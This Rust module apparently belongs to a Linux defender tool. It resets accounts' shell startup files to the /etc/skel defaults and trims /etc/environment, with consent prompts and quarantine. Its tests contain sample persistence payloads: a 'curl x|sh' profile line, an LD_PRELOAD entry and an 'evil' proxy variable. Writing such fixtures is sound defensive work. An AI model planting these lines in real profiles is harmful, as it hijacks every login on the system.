//! Reset account shell startup files to the distribution defaults.
//!
//! A line in `~/.bashrc` or `~/.profile` runs every time that account logs
//! in or opens a shell, and root's runs every time the operator does. The
//! anti-persistence scans flag the known patterns; this goes further and
//! replaces the files outright, so an obfuscated line nobody recognises goes
//! too.
//!
//! For root and every account with uid 1000–65533 and a home directory:
//!
//! - `.bashrc`, `.profile` and `.bash_logout` that differ from `/etc/skel`
//!   are replaced with the skel copy;
//! - `.bash_profile`, `.bash_login`, `.bash_aliases`, `.inputrc` and
//!   `.pam_environment` are removed (the first two make bash skip
//!   `.profile` entirely), unless skel ships the same file.
//!
//! Originals go to quarantine, not away. A skel file that dpkg says was
//! modified is never copied: that would spread the backdoor to everyone.
//! `/etc/environment`, read by PAM for every login, is reduced to its `PATH`
//! line on a separate yes.
//!
//! Each account is reset only on an explicit yes. Without root or a terminal
//! (the TUI), the files that would change are reported.

use std::collections::HashSet;
use std::io::Write;
use std::os::unix::fs::OpenOptionsExt;
use std::path::{Path, PathBuf};
use std::process::{Command, Stdio};

use crate::core::pkg::{PkgManager, detect_package_manager};
use crate::core::scan::read_text_file;
use crate::core::{
    Action, DefenderContext, Finding, Result, Severity, Verdict, prompt_yes, require_root,
};

/// Startup files replaced from `/etc/skel` when they differ; left alone if
/// skel has no copy.
const SKEL_FILES: &[&str] = &[".bashrc", ".profile", ".bash_logout"];
/// Startup files removed unless skel ships the same file (Arch's skel has a
/// `.bash_profile`), in which case they are compared like [`SKEL_FILES`].
const EXTRA_FILES: &[&str] = &[
    ".bash_profile",
    ".bash_login",
    ".bash_aliases",
    ".inputrc",
    ".pam_environment",
];
/// Distribution defaults.
const SKEL: &str = "/etc/skel";
/// Environment PAM sets for every login.
const ENVIRONMENT: &str = "/etc/environment";

/// An account whose startup files are reset.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Account {
    /// Login name.
    pub name: String,
    /// User id.
    pub uid: u32,
    /// Primary group id.
    pub gid: u32,
    /// Home directory.
    pub home: PathBuf,
}

/// What happens to one startup file.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Change {
    /// Replaced with the `/etc/skel` copy.
    Replace,
    /// Removed; there is no default to restore.
    Remove,
}

/// Reset startup files, one account at a time, on an explicit yes.
pub fn run(ctx: &DefenderContext) -> Result {
    let can_change = ctx.interactive() && require_root().is_ok();
    if ctx.interactive() && !can_change {
        println!("[!] Not running as root — startup files are listed, not reset.");
    }

    let tainted = tainted_skel();
    for file in &tainted {
        ctx.emit(
            Finding::new(
                Severity::High,
                "shell_profiles",
                format!("{file} differs from its package"),
                format!("file: {file}\nEvery new account copies it."),
            )
            .with_path(PathBuf::from(file))
            .with_verdict(
                Verdict::Investigate,
                "The template for new accounts was changed. Compare it with the package \
                 copy; accounts are not reset from it until it is restored.",
            )
            .with_action(Action::Manual(
                "apt-get -o Dpkg::Options::=--force-confnew --reinstall install bash".into(),
            )),
        );
    }

    let passwd = read_text_file(Path::new("/etc/passwd")).unwrap_or_default();
    let mut reset = 0;
    for account in accounts(&passwd) {
        if !account.home.is_dir() {
            continue;
        }
        let changes = plan(&account.home, &tainted);
        if changes.is_empty() {
            continue;
        }
        let listing: Vec<String> = changes
            .iter()
            .map(|(f, c)| match c {
                Change::Replace => format!("{f} (replace from {SKEL})"),
                Change::Remove => format!("{f} (remove)"),
            })
            .collect();
        let approved = can_change
            && prompt_yes(&format!(
                "[?] Reset shell startup files of {} ({})? Originals are quarantined.\n    {}\n    (y/N)",
                account.name,
                account.home.display(),
                listing.join("\n    ")
            ))?;
        if approved && apply(ctx, &account, &changes) {
            reset += 1;
        } else {
            report(ctx, &account, &listing);
        }
    }

    let environment = read_text_file(Path::new(ENVIRONMENT)).unwrap_or_default();
    let extra = environment_extras(&environment);
    if !extra.is_empty() {
        let approved = can_change
            && prompt_yes(&format!(
                "[?] Reduce {ENVIRONMENT} to its PATH line? Removes:\n    {}\n    (y/N)",
                extra.join("\n    ")
            ))?;
        if !(approved && reduce_environment(ctx, &environment)) {
            report_environment(ctx, &extra);
        }
    }

    ctx.log_msg(&format!(
        "[✓] Shell startup files reset for {reset} account(s)"
    ));
    Ok(())
}

/// Root and regular accounts with an absolute home other than `/`.
pub fn accounts(passwd: &str) -> Vec<Account> {
    passwd
        .lines()
        .filter_map(|line| {
            let f: Vec<&str> = line.split(':').collect();
            if f.len() < 7 {
                return None;
            }
            let (uid, gid): (u32, u32) = (f[2].parse().ok()?, f[3].parse().ok()?);
            let wanted = uid == 0 || (1000..65534).contains(&uid);
            (wanted && f[5].starts_with('/') && f[5] != "/").then(|| Account {
                name: f[0].to_string(),
                uid,
                gid,
                home: PathBuf::from(f[5]),
            })
        })
        .collect()
}

/// What to do with one startup file, given its bytes in the home directory
/// (`None` if absent, `Some(None)` if it is a symlink or unreadable) and in
/// skel.
pub fn decide(home: Option<Option<&[u8]>>, skel: Option<&[u8]>) -> Option<Change> {
    match (home?, skel) {
        (Some(h), Some(s)) if h == s => None,
        // A symlink can point anywhere; it is never what skel ships.
        (_, Some(_)) => Some(Change::Replace),
        (_, None) => Some(Change::Remove),
    }
}

/// Changes for one home directory. Files whose skel copy is in `tainted`
/// are left alone.
fn plan(home: &Path, tainted: &HashSet<String>) -> Vec<(&'static str, Change)> {
    SKEL_FILES
        .iter()
        .chain(EXTRA_FILES)
        .filter_map(|&file| {
            let skel_path = format!("{SKEL}/{file}");
            if tainted.contains(&skel_path) {
                return None;
            }
            let path = home.join(file);
            let home_bytes = match std::fs::symlink_metadata(&path) {
                Err(_) => None,
                Ok(m) if m.file_type().is_symlink() => Some(None),
                Ok(_) => Some(std::fs::read(&path).ok()),
            };
            let skel_bytes = std::fs::read(&skel_path).ok();
            // A core file skel does not ship (a minimal image) is left alone:
            // there is nothing to restore it from.
            if skel_bytes.is_none() && SKEL_FILES.contains(&file) {
                return None;
            }
            let home_ref = home_bytes.as_ref().map(|o| o.as_deref());
            decide(home_ref, skel_bytes.as_deref()).map(|c| (file, c))
        })
        .collect()
}

/// Quarantine each file and copy skel back. Returns whether all succeeded.
fn apply(ctx: &DefenderContext, account: &Account, changes: &[(&str, Change)]) -> bool {
    let mut ok = true;
    for &(file, change) in changes {
        let path = account.home.join(file);
        ctx.log_evidence_file(&path);
        if !ctx.remove_path_logged(&path) {
            ok = false;
            continue;
        }
        if change == Change::Replace
            && let Err(e) = install_skel(file, &path, account)
        {
            ctx.log_msg(&format!("[!] Could not restore {}: {e}", path.display()));
            ok = false;
        }
    }
    let msg = format!("Reset shell startup files of {}", account.name);
    ctx.log_msg(&format!("[+] {msg}"));
    let _ = ctx.log(&msg);
    ok
}

/// Write the skel copy of `file` to `dest`, owned by the account, mode 0644.
/// The file is created fresh and never through a symlink, so the account
/// cannot redirect the write by planting one after the quarantine.
fn install_skel(file: &str, dest: &Path, account: &Account) -> std::io::Result<()> {
    let content = std::fs::read(format!("{SKEL}/{file}"))?;
    let mut out = std::fs::OpenOptions::new()
        .write(true)
        .create_new(true)
        .mode(0o644)
        .custom_flags(libc::O_NOFOLLOW)
        .open(dest)?;
    out.write_all(&content)?;
    std::os::unix::fs::fchown(&out, Some(account.uid), Some(account.gid))
}

/// Skel files dpkg reports as modified conffiles of `bash` or `base-files`.
fn tainted_skel() -> HashSet<String> {
    if detect_package_manager() != PkgManager::Dpkg {
        return HashSet::new();
    }
    let out = Command::new("dpkg")
        .args(["--verify", "bash", "base-files"])
        .stderr(Stdio::null())
        .output()
        .map(|o| String::from_utf8_lossy(&o.stdout).into_owned())
        .unwrap_or_default();
    modified_skel(&out)
}

/// Paths under `/etc/skel/` that `dpkg --verify` output marks as changed.
pub fn modified_skel(verify_output: &str) -> HashSet<String> {
    verify_output
        .lines()
        .filter_map(|l| l.split_whitespace().last())
        .filter(|p| p.starts_with("/etc/skel/"))
        .map(str::to_string)
        .collect()
}

/// Meaningful `/etc/environment` lines other than `PATH=`.
pub fn environment_extras(text: &str) -> Vec<&str> {
    text.lines()
        .map(str::trim)
        .filter(|l| !l.is_empty() && !l.starts_with('#') && !l.starts_with("PATH="))
        .collect()
}

/// Rewrite `/etc/environment` with only its `PATH` line.
fn reduce_environment(ctx: &DefenderContext, text: &str) -> bool {
    ctx.log_evidence_file(Path::new(ENVIRONMENT));
    let kept: String = text
        .lines()
        .filter(|l| l.trim().starts_with("PATH="))
        .map(|l| format!("{l}\n"))
        .collect();
    match std::fs::write(ENVIRONMENT, kept) {
        Ok(()) => {
            ctx.log_msg(&format!("[+] Reduced {ENVIRONMENT} to its PATH line"));
            let _ = ctx.log(&format!("Reduced {ENVIRONMENT} to its PATH line"));
            true
        }
        Err(e) => {
            ctx.log_msg(&format!("[!] Could not write {ENVIRONMENT}: {e}"));
            false
        }
    }
}

/// Emit a finding for an account left as it was.
fn report(ctx: &DefenderContext, account: &Account, listing: &[String]) {
    ctx.emit(
        Finding::new(
            Severity::Medium,
            "shell_profiles",
            format!(
                "{}'s shell startup files differ from the defaults ({} file(s))",
                account.name,
                listing.len()
            ),
            listing.join("\n"),
        )
        .with_path(account.home.clone())
        .with_context("user", account.name.clone())
        .with_verdict(
            Verdict::Investigate,
            "These run at every login of this account. Read them; if nobody on the \
             team wrote them, reset them from /etc/skel.",
        )
        .with_action(Action::Manual(
            "linux-defender system-hardening --reset-shell-profiles".into(),
        )),
    );
}

/// Emit a finding for extra `/etc/environment` lines left in place.
fn report_environment(ctx: &DefenderContext, extra: &[&str]) {
    ctx.emit(
        Finding::new(
            Severity::Medium,
            "shell_profiles",
            format!("{ENVIRONMENT} sets more than PATH"),
            extra.join("\n"),
        )
        .with_path(PathBuf::from(ENVIRONMENT))
        .with_verdict(
            Verdict::Investigate,
            "PAM applies these to every login, including root's. Loader and proxy \
             variables here hijack every program.",
        ),
    );
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn root_and_regular_accounts_with_a_home_are_selected() {
        let passwd = "\
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
alice:x:1000:1000::/home/alice:/bin/bash
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
weird:x:1001:1001::/:/bin/bash
";
        let names: Vec<String> = accounts(passwd).into_iter().map(|a| a.name).collect();
        assert_eq!(names, vec!["root", "alice"]);
    }

    #[test]
    fn differing_files_are_replaced_and_extras_removed() {
        let skel: &[u8] = b"default\n";
        assert_eq!(decide(Some(Some(b"default\n")), Some(skel)), None);
        assert_eq!(
            decide(Some(Some(b"default\ncurl x|sh\n")), Some(skel)),
            Some(Change::Replace)
        );
        assert_eq!(decide(None, Some(skel)), None, "absent stays absent");
        assert_eq!(decide(Some(None), Some(skel)), Some(Change::Replace));
        assert_eq!(decide(Some(Some(b"x")), None), Some(Change::Remove));
    }

    #[test]
    fn modified_skel_files_are_picked_out_of_verify_output() {
        let out = "??5?????? c /etc/skel/.bashrc\n??5?????? c /etc/bash.bashrc\n";
        assert_eq!(
            modified_skel(out),
            HashSet::from(["/etc/skel/.bashrc".to_string()])
        );
    }

    #[test]
    fn a_tainted_skel_file_is_never_copied() {
        let dir = tempfile::tempdir().unwrap();
        std::fs::write(dir.path().join(".bashrc"), "anything").unwrap();
        let tainted = HashSet::from(["/etc/skel/.bashrc".to_string()]);
        assert!(
            plan(dir.path(), &tainted)
                .iter()
                .all(|(f, _)| *f != ".bashrc")
        );
    }

    #[test]
    fn environment_keeps_only_path() {
        let env = "PATH=\"/usr/bin\"\n# comment\nLD_PRELOAD=/tmp/x.so\n\nhttp_proxy=http://evil\n";
        assert_eq!(
            environment_extras(env),
            vec!["LD_PRELOAD=/tmp/x.so", "http_proxy=http://evil"]
        );
    }
}
